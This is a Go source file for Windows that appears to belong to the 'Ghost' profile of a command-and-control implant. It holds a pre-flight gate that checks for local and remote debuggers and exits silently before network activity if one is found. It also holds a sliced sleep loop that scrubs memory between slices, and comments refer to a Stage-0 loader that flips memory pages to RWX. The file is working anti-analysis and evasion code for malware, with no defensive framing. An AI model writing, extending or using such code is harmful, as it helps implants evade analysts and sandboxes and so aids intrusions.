//go:build ghost && windows

package main

import (
	"context"
	"errors"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
)

var (
	ghostKernel32            = windows.NewLazySystemDLL("kernel32.dll")
	ghostIsDebuggerPresent   = ghostKernel32.NewProc("IsDebuggerPresent")
	ghostCheckRemoteDebugger = ghostKernel32.NewProc("CheckRemoteDebuggerPresent")
)

// profilePreFlight implements the Ghost Stage-0 environment gate: it exits
// silently before any network activity when a debugger is attached (lab static
// analysis / dynamic triage environment).
func profilePreFlight() error {
	if r, _, _ := ghostIsDebuggerPresent.Call(); r != 0 {
		return errors.New("ghost gate: local debugger present")
	}
	var present int32
	proc := windows.CurrentProcess()
	if r, _, _ := ghostCheckRemoteDebugger.Call(uintptr(proc), uintptr(unsafe.Pointer(&present))); r != 0 && present != 0 {
		return errors.New("ghost gate: remote debugger present")
	}
	return nil
}

// profileSleep provides the Ghost single-thread sleep loop: periodic slices
// with transient-buffer scrub between them, waking early when the task
// runtime signals a finished task. (Full .text/heap RWX flipping is
// intentionally left to the optional native C/ASM Stage-0 loader; the Go
// Ghost profile avoids unsafe page protection changes while the Go runtime
// retains its own threads.)
func profileSleep(ctx context.Context, wake <-chan struct{}, d time.Duration) bool {
	if d <= 0 {
		return true
	}
	steps := 4
	if d < 4*time.Millisecond {
		steps = 1
	}
	step := d / time.Duration(steps)
	for i := 0; i < steps; i++ {
		wait := step
		if i == steps-1 {
			wait = d - step*time.Duration(steps-1)
		}
		timer := time.NewTimer(wait)
		select {
		case <-ctx.Done():
			timer.Stop()
			return false
		case <-wake:
			timer.Stop()
			return true
		case <-timer.C:
		}
		ghostScrub()
	}
	return true
}

var ghostScratch [256]byte

func ghostScrub() {
	for i := range ghostScratch {
		ghostScratch[i] = byte(i) ^ byte(i*31+7)
	}
	clear(ghostScratch[:])
}
